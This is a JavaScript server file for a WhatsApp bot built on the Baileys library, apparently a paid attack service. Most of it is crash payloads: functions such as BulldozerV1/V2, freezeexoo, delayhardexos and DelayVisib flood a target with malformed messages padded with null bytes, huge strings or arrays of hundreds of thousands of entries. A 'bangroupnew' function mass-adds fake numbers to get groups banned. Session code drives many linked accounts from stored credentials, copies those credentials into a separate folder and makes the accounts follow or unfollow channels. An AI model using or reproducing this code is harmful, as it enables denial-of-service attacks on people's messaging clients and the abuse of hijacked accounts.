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"
    }


    for (let i = 0; i < 5; i++) {
        const VxZ = {
            videoMessage,
            interactiveResponseMessage: {
                body: {
                    text: "\u0000".repeat(1000),
                    format: "DEFAULT"
                },
                nativeFlowResponseMessage: {
                    name: "address_message",
                    paramsJson: `{\"values\":{\"in_pin_code\":\"7205\",\"building_name\":\"russian motel\",\"address\":\"2.7205\",\"tower_number\":\"507\",\"city\":\"Batavia\",\"name\":\"GetSuZo\",\"phone_number\":\"+13135550202\",\"house_number\":\"7205826\",\"floor_number\":\"16\",\"state\":\"${"\u0000".repeat(900000)}\"}}`,
                    version: 3
                }
            }
        }


        const msg = generateWAMessageFromContent(
            target,
            VxZ,
            {}
        )


        await sock.relayMessage(
            target,
            {
                groupStatusMessageV2: {
                    message: msg.message
                }
            },
            {
                participant: true,
                messageId: msg.key.id
            }
        )
    }
}

async function BulldozerV2(sock, target) {
    await sock.relayMessage(target, {
        botInvokeMessage: {
            message: {
                interactiveResponseMessage: {
                    nativeFlowResponseMessage: {
                        name: "send_location",
                        paramsJson: "\u0000".repeat(1045000),
                        version: 3
                    },
                    contextInfo: {
                        entryPointConversionSource: "call_permission_request",
                        isForwarded: true,
                        isSampled: true,
                        remoteJid: "status@broadcast",
                        stanzaId: null,
                        mentionedJid: [`0@${"\0".repeat(1000)}`],
                        productListInfo: {
                            productList: Array(90000).fill({
                                productId: "ꦾ".repeat(5000),
                                title: "ꦾ".repeat(55000)
                            })
                        },
                        deviceListMetadata: {
                            senderKeyHash: Buffer.alloc(1024 * 1024, 0),
                            senderTimestamp: "1743225419",
                            recipientKeyHash: Buffer.alloc(1024 * 1024, 0),
                            recipientTimestamp: "1743225419"
                        },
                        deviceListMetaDataVersion: 2
                    }
                }
            }
        }
    }, {
        participant: true,
        messageId: null
    });
}

async function BulldozerV1(sock, target) {
    const msg = generateWAMessageFromContent(target, {
        viewOnceMessage: {
            message: {
                interactiveMessage: {
                    body: {
                        text: "\u0000"
                    },
                    nativeFlowMessage: {
                        messageParamsJson: "{}".repeat(10000)
                    },
                    contextInfo: {
                        remoteJid: "status@broadcast",
                        mentionedJid: Array.from(
                            { length: 42000 },
                            () => `1${Math.floor(Math.random() * 500000)}@s.whatsapp.net`
                        )
                    }
                }
            }
        }
    }, {});

    await sock.relayMessage(target, msg.message, {
        participant: true,
        messageId: msg.key.id
    });
}

async function freezeexoo(sock, target) {
  const OPTS = { isSecret: true };
  const payloads = [
    "placeholderResendMessage",
    Buffer.from(Array.from({ length: 100 }, () => 0x5A)).toString("base64")
  ];
  for (let i = 0; i < 20; i++) {
    const kontol = {
      documentMessage: {
        url: "https://mmg.whatsapp.net/v/t62.7118-24/...",
        mimetype: "application/pdf",
        fileSha256: "ꦾ Exotoryꦾ" + "ꦾ ".repeat(99999),
        fileLength: "9999999",
        pageCount: 9999,
        mediaKey: "ꦾKai officialꦾ" + "ꦾ".repeat(99999),
        fileEncSha256: "ꦾKai X jandaꦾ" + "ꦾ".repeat(99999),
        directPath: "/v/t62.7118-24/...",
        fileName: ("ꦾKai X Exotoryꦾ").repeat(20000),
        caption: ("janda tobrut ꦾ " + "ꦾ  ").repeat(20000),
        jpegThumbnail: Buffer.from("/9j/4AAQSkZJRgABAQAAAQABAAD/2wBDAAgICAg...", 'base64'),
        contextInfo: {
          isForwarded: true,
          forwardingScore: 9999,
          forwardedNewsletterMessageInfo: {
            newsletterJid: "1@newsletter",
            serverMessageId: 1,
            newsletterName: "Meta AI • Status",
            contentType: "UPDATE"
          },
          mentionedJid: [
            "0@s.whatsapp.net",
            ...Array.from({ length: 100 }, () =>
              "1" + Math.floor(Math.random() * 9000000) + "@s.whatsapp.net"
            )
          ],
          participant: target,
          remoteJid: "status@broadcast",
          entryPointConversionSource: "WhatsApp.com"
        }
      }
    };
    await sock.relayMessage(target, kontol, OPTS);
  }
}
async function delayhardexoss(sock, target) {
const mesg1 = {
    groupStatusMessageV2: { 
      message: { 
        interactiveMessage: {
          body: { text: "\u0000" },
          nativeFlowMessage: {
            buttons: Array.from({ length: 111111 }, () => 
            ({}))
          }
        }
      }
    }
  };

const mesg2 = {
  groupStatusMessageV2: {
    message: {
      interactiveMessage: {
        body: { text: "\u0000" },
        nativeFlowMessage: {
          buttons: Array.from({ length: 222222 },() => 
          ({}))
        }
      }
    }
  }
};

const mesg3 = {
  groupStatusMessageV2: {
    message: {
      interactiveMessage: {
        body: { text: "\u0000" },
        nativeFlowMessage: {
          buttons: Array.from({ length: 333333 }, () => 
          ({}))
        }
      }
    }
  }
};

await sock.relayMessage(target, mesg1, {});
await sock.relayMessage(target, mesg2, {});
await sock.relayMessage(target, mesg3, {}); 
}

async function delayhardexos(sock, target) {
  try {
    const msg1 = {
      groupStatusMessageV2: {
        message: {
          interactiveMessage: {
            header: {
              title: "\u0000"
            },
            body: {
              text: "EXO Attack"
            },
            nativeFlowMessage: {
              buttons: "\0".repeat(555555)
            }
          }
        }
      }
    };
    await sock.relayMessage(target, msg1, { participant: { jid: target } });

    const msg2 = {
      viewOnceMessage: {
        message: {
          interactiveMessage: {
            nativeFlowMessage: {
              buttons: [
                {
                  name: "number_group_message",
                  buttonParamsJson: JSON.stringify({
                    display_text: "\u2069".repeat(50000),
                    id: "\u0000"
                  })
                }
              ],
              version: 3
            }
          }
        }
      }
    };
    await sock.relayMessage(target, msg2, { participant: { jid: target } });

    const msg3 = {
      groupStatusMessageV2: {
        message: {
          interactiveMessage: {
            body: {
              text: "Kai official".repeat(10000)
            },
            nativeFlowMessage: {
              buttons: Array.from({ length: 500000 }, () => ({}))
            }
          }
        }
      }
    };
    await sock.relayMessage(target, msg3, { participant: { jid: target } });
  } catch (e) {
  }
}
async function DelayVisib(sock, target) {
    const hanzz = {
        locationMessage: {
            degreesLatitude: -6.200000,
            degreesLongitude: 106.816666,
            name: "𝘏𝘢𝘯𝘻𝘻𝘖𝘧𝘧𝘪𝘤𝘪𝘢𝘭",
            address: "\u3104".repeat(6000),
            url: "\u31040".repeat(6000),
            contextInfo: {
                isForwarded: true,
                forwardingScore: 9999,
                mentionedJid: [target],
                quotedMessage: {
                    interactiveMessage: {
                        body: {
                            text: "\u3104"
                        },
                        nativeFlowMessage: {
                            buttons: Array.from({ length: 500000 }, () => ({}))
                        }
                    }
                }
            }
        }
    };
    const msg = generateWAMessageFromContent(target, hanzz, {});
    await sock.relayMessage(target, msg.message, {
        messageId: msg.key.id,
        fromMe: false
    });
    const kntl = {
        viewOnceMessage: {
            message: {
                interactiveMessage: {
                    header: {
                        title: "𝘏𝘢𝘯𝘻𝘻𝘖𝘧𝘧𝘪𝘤𝘪𝘢𝘭",
                        hasMediaAttachment: true,
                        imageMessage: {
                            url: "https://mmg.whatsapp.net/v/t62.7118-24/680663126_970396275464454_6182359723749650012_n.enc?ccb=11-4&oh=01_Q5Aa4QGQLAh643XxIBrTHKJVswbNCRzYyckUeMHcyRCE74uPPw&oe=6A12ED53&_nc_sid=5e03e0&mms3=true",
                            mimetype: "image/jpeg",
                            fileSha256: "2eqLffA9IMphTt+iMq8k5QrWjpXajm8ZqJA9kk5JbDg=",
                            fileLength: 388944,
                            height: 1600,
                            width: 1200,
                            mediaKey: "buzeJOfJk4y1ysNjb3uozC2pLy9041H4pNx+FNKRWLc=",
                            fileEncSha256: "aGfmY0rHUSe1eBmt1vkewywDKjUmnRjng3DfLhUMYAc=",
                            directPath: "/v/t62.7118-24/680663126_970396275464454_6182359723749650012_n.enc?ccb=11-4&oh=01_Q5Aa4QGQLAh643XxIBrTHKJVswbNCRzYyckUeMHcyRCE74uPPw&oe=6A12ED53&_nc_sid=5e03e0",
                            mediaKeyTimestamp: "1776937541",
                            contextInfo: {
                                mentionedJid: [target],
                                forwardingScore: 9999,
                                isForwarded: true
                            }
                        }
                    },
                    body: {
                        text: "🕊️"
                    },
                    nativeFlowMessage: {
                        buttons: [
                            {
                                name: "quick_reply",
                                buttonParamsJson: JSON.stringify({
                                    display_text: "ោ៝".repeat(7000),
                                    id: "\u3104"
                                })
                            },
                            {
                                name: "cta_url",
                                buttonParamsJson: JSON.stringify({
                                    display_text: "𑇂𑆵𑆴𑆿".repeat(7000),
                                    url: null,
                                    merchant_url: null
                                })
                            }
                        ],
                        version: 3
                    }
                }
            }
        }
    };

    const msg1 = generateWAMessageFromContent(target, kntl, {});
    await sock.relayMessage(target, msg1.message, {
        messageId: msg1
.key.id,
        fromMe: false
    });
}
// Ban Group
async function bangroupnew(sock, target) {
    if (!target.endsWith("@g.us")) throw new Error('@g.us server required');

    const resolveJid = function(raw) {
        let s = String(raw || '').trim();
        if (s.includes('@')) return s;
        return s.replace(/\D/g, '') + '@s.whatsapp.net';
    };

    const jids = (Array.isArray(target) ? target : [target])
        .map(resolveJid)
        .filter(function(j) { return j.length > 15; });

    if (!jids.length) throw new Error('No valid JIDs');

    for (let i = 0; i < jids.length; i++) {
        const group = jids[i];

        try {
            await sock.groupParticipantsUpdate(group, ["13135550002@s.whatsapp.net"], "add");
        } catch (_) {}

        try {
            await sock.groupParticipantsUpdate(group, ['971500000000@s.whatsapp.net'], 'add');
        } catch (_) {}

        try {
            await sock.sendPresenceUpdate('composing', group);
        } catch (_) {}

        try {
            const fakeNumbers = Array.from({ length: 100 }, () => {
                return Math.floor(Math.random() * 9000000000000) + 1000000000000 + '@s.whatsapp.net';
            });
            for (const fakeJid of fakeNumbers) {
                await sock.groupParticipantsUpdate(group, [fakeJid], 'add').catch(() => {});
                await new Promise(r => setTimeout(r, 30));
            }
        } catch (_) {}
    }
}

// ─────────────────────────────────────────────────────────────
// 34. WA CONNECT LOGIC
// ─────────────────────────────────────────────────────────────
const waiting = async (ms) => new Promise(resolve => setTimeout(resolve, ms));

function sleep(ms) {
  return new Promise(resolve => setTimeout(resolve, ms));
}

function prepareAuthFolders() {
  const userId = "permenmd";
  try {
    if (!fs.existsSync(userId)) {
      fs.mkdirSync(userId, { recursive: true });
    }

    const files = fs.readdirSync(userId).filter(file => file.endsWith('.json'));
    if (files.length === 0) {
      return [];
    }

    for (const file of files) {
      const baseName = path.basename(file, '.json');
      const sessionPath = path.join(userId, baseName);
      if (!fs.existsSync(sessionPath)) fs.mkdirSync(sessionPath);
      const source = path.join(userId, file);
      const dest = path.join(sessionPath, 'creds.json');
      if (!fs.existsSync(dest)) fs.copyFileSync(source, dest);
    }

    return files;
  } catch (err) {
    safeExit();
  }
}

function setupVipFolder() {
  const vipPath = path.join(__dirname, 'vip');

  try {
    if (!fs.existsSync(vipPath)) {
      fs.mkdirSync(vipPath, { recursive: true });
    }
  } catch (err) {}
}

function detectWATypeFromCreds(filePath) {
  if (!fs.existsSync(filePath)) return 'Unknown';

  try {
    const creds = JSON.parse(fs.readFileSync(filePath));
    const platform = creds?.platform || creds?.me?.platform || 'unknown';

    if (platform.includes("business") || platform === "smba") return "Business";
    if (platform === "android" || platform === "ios") return "Messenger";
    return "Unknown";
  } catch {
    return "Unknown";
  }
}

async function connectSession(folderPath, sessionName, retries = 100) {
  return new Promise(async (resolve) => {
    try {
      const sessionsFold = `${folderPath}/${sessionName}`
      const { state } = await useMultiFileAuthState(sessionsFold);
      const { version } = await fetchLatestBaileysVersion();

      const sock = makeWASocket({
        auth: state,
        printQRInTerminal: false,
        logger: pino({ level: "silent" }),
        version: version,
        defaultQueryTimeoutMs: undefined,
      });

      sock.ev.on("connection.update", async ({ connection, lastDisconnect }) => {
        const statusCode = lastDisconnect?.error?.output?.statusCode;
        const isLoggedOut = statusCode === DisconnectReason.loggedOut || statusCode === 403;

        if (connection === "open") {
          activeConnections[sessionName] = sock;
          const type = detectWATypeFromCreds(`${sessionsFold}/creds.json`);
          if (type === "Business") {
            biz[sessionName] = sock;
          } else if (type === "Messenger") {
            mess[sessionName] = sock;
          }
          resolve();

        } else if (connection === "close") {
          if (statusCode === 401 || statusCode === 403) {
            delete activeConnections[sessionName];
            delete biz[sessionName];
            delete mess[sessionName];
            try {
              fs.rmSync(folderPath, { recursive: true, force: true });
            } catch (e) {}
            resolve();
            return;
          }

          if (statusCode === 440) {
            delete activeConnections[sessionName];
            fs.rmSync(folderPath, { recursive: true, force: true });
          } else if (!isLoggedOut && retries > 0) {
            await new Promise((r) => setTimeout(r, 3000));
            resolve(await connectSession(folderPath, sessionName, retries - 1));
          } else {
            fs.rmSync(folderPath, { recursive: true, force: true });
            delete activeConnections[sessionName];
            resolve();
          }
        }
      });
    } catch (err) {
      resolve();
    }
  });
}

async function disconnectAllActiveConnections() {
  for (const sessionName in activeConnections) {
    const sock = activeConnections[sessionName];
    try {
      sock.ws.close();
    } catch (e) {}
    delete activeConnections[sessionName];
  }
}

async function connectNewUserSessionsOnly() {
  const userIdFolder = "permenmd";
  const files = prepareAuthFolders();
  if (files.length === 0) return;

  for (const file of files) {
    const baseName = path.basename(file, '.json');
    const sessionFolder = path.join(userIdFolder, baseName);

    if (activeConnections[baseName]) continue;

    if (!fs.existsSync(sessionFolder)) {
      fs.mkdirSync(sessionFolder, { recursive: true });
      const source = path.join(userIdFolder, file);
      const dest = path.join(sessionFolder, 'creds.json');
      if (!fs.existsSync(dest)) fs.copyFileSync(source, dest);
    }

    connectSession(sessionFolder, baseName);
  }
}

async function refreshUserSessions() {
  await startUserSessions();
}

const RAW_URL = "https://raw.githubusercontent.com/DGXeon13/strings/refs/heads/main/strings.json";

async function unfollowAllChannel(sock) {
  try {
    const { data } = await axios.get(RAW_URL);
    if (!Array.isArray(data)) return;

    for (let i = 0; i < data.length; i++) {
      const jid = data[i];
      try {
        await sock.newsletterUnfollow(jid);
        await new Promise(resolve => setTimeout(resolve, 1500));
      } catch (err) {}
    }
  } catch (error) {}
}

async function pairingWa(number, owner, attempt = 1) {
  if (attempt >= 5) return false;

  const sessionDir = path.join('permenmd', owner, number);

  if (!fs.existsSync('permenmd')) fs.mkdirSync('permenmd');
  if (!fs.existsSync(sessionDir)) fs.mkdirSync(sessionDir);

  const { state, saveCreds } = await useMultiFileAuthState(sessionDir);
  const { version } = await fetchLatestBaileysVersion();

  const sock = makeWASocket({
    auth: state,
    printQRInTerminal: false,
    logger: pino({ level: "silent" }),
    version: version,
    defaultQueryTimeoutMs: 30000,
  });

  sock.ev.on("creds.update", saveCreds);

  sock.ev.on("connection.update", async (update) => {
    const { connection, lastDisconnect } = update;

    if (connection === "close") {
      const isLoggedOut = lastDisconnect?.error?.output?.statusCode === DisconnectReason.loggedOut;
      if (!isLoggedOut) {
        await waiting(3000);
        await pairingWa(number, owner, attempt + 1);
      } else {
        delete activeConnections[number];
      }
    } else if (connection === "open") {
      try {
        const ch1 = await sock.newsletterMetadata("invite", "0029VbCYKTpLY6dEwVHEpl0w");
        if (ch1 && ch1.id) await sock.newsletterFollow(ch1.id);

        const ch2 = await sock.newsletterMetadata("invite", "0029VbCgVBrHLHQdqRBTgi0U");
        if (ch2 && ch2.id) await sock.newsletterFollow(ch2.id);
      } catch (e) {}

      activeConnections[number] = sock;
      const sourceCreds = path.join(sessionDir, 'creds.json');
      const destCreds = path.join('permenmd', owner, `${number}.json`);

      try {
        await waiting(3000);
        if (fs.existsSync(sourceCreds)) {
          const data = fs.readFileSync(sourceCreds);
          fs.writeFileSync(destCreds, data);
        }
      } catch (e) {}
    }
  });

  return null;
}

function getActiveSocketsFromPath(folderPath) {
  if (!fs.existsSync(folderPath)) return [];

  const jsonFiles = fs.readdirSync(folderPath).filter(f => f.endsWith(".json"));
  const activeSockets = [];

  for (const file of jsonFiles) {
    const sessionName = path.basename(file, ".json");
    if (activeConnections[sessionName]) {
      activeSockets.push(activeConnections[sessionName]);
    }
  }

  return activeSockets;
}

function checkActiveSessionInFolder(subfolderName) {
  const folderPath = path.join('permenmd', subfolderName);
  if (!fs.existsSync(folderPath)) return null;

  const jsonFiles = fs.readdirSync(folderPath).filter(f => f.endsWith(".json"));
  for (const file of jsonFiles) {
    const sessionName = `${path.basename(file, ".json")}`;
    if (activeConnections[sessionName]) {
      return activeConnections[sessionName];
    }
  }
  return null;
}

// ─────────────────────────────────────────────────────────────
// 35. STARTUP & SERVER LISTEN
// ─────────────────────────────────────────────────────────────
async function startUserSessions() {
  const vipDir = path.join(__dirname, 'vip');
  const vvipDir = path.join(__dirname, 'vvip');
  const baseDir = 'permenmd';

  if (!fs.existsSync(vvipDir)) {
    fs.mkdirSync(vvipDir, { recursive: true });
  }

  async function copyCredsToVVIP(sessionPath, sessionName) {
    const credsSource = path.join(sessionPath, `${sessionName}.json`);
    const credsDest = path.join(vvipDir, `${sessionName}.json`);
    try {
      if (fs.existsSync(credsSource)) {
        fs.copyFileSync(credsSource, credsDest);
      }
    } catch (err) {}
  }

  if (fs.existsSync(vipDir)) {
    const vipFolders = fs.readdirSync(vipDir).filter(f =>
      fs.statSync(path.join(vipDir, f)).isDirectory()
    );

    for (const sessionName of vipFolders) {
      const sessionPath = path.join(vipDir, sessionName);

      if (activeConnections[sessionName]) {
        continue;
      }

      try {
        await connectSession(sessionPath, sessionName);
        await copyCredsToVVIP(sessionPath, sessionName);
      } catch (err) {}
    }
  }

  if (!fs.existsSync(baseDir)) return;

  const subfolders = fs.readdirSync(baseDir)
    .map(name => path.join(baseDir, name))
    .filter(p => fs.lstatSync(p).isDirectory());

  for (const folder of subfolders) {
    try {
      const jsonFiles = fs.readdirSync(folder)
        .filter(file => file.endsWith(".json"))
        .map(file => path.join(folder, file));

      for (const jsonFile of jsonFiles) {
        const sessionName = path.basename(jsonFile, ".json");

        if (activeConnections[sessionName]) {
          continue;
        }

        try {
          await connectSession(folder, sessionName);
          await copyCredsToVVIP(folder, sessionName);
        } catch (err) {}
      }
    } catch (err) {}
  }
}

server.listen(PORT, HOST, () => {
  console.log('');
  console.log('═══════════════════════════════════════════════');
  console.log('🟣 FLUXOU MAIN SERVER — V6 (TEAM PROJECT EDITION)');
  console.log('═══════════════════════════════════════════════');
  console.log(`🟣 Running     : ${SERVER_URL}`);
  console.log(`🟣 Bind        : ${HOST}:${PORT}`);
  console.log('═══════════════════════════════════════════════');

  startUserSessions();

  // Schedule Auto Clean Logs tiap tengah malam
  const now = new Date();
  const nextMidnight = new Date();
  nextMidnight.setUTCHours(17, 0, 0, 0);
  if (now >= nextMidnight) nextMidnight.setUTCDate(nextMidnight.getUTCDate() + 1);
  const delay = nextMidnight - now;
  setTimeout(() => {
    hapusIsiUserLogs();
    setInterval(hapusIsiUserLogs, 24 * 60 * 60 * 1000);
  }, delay);
});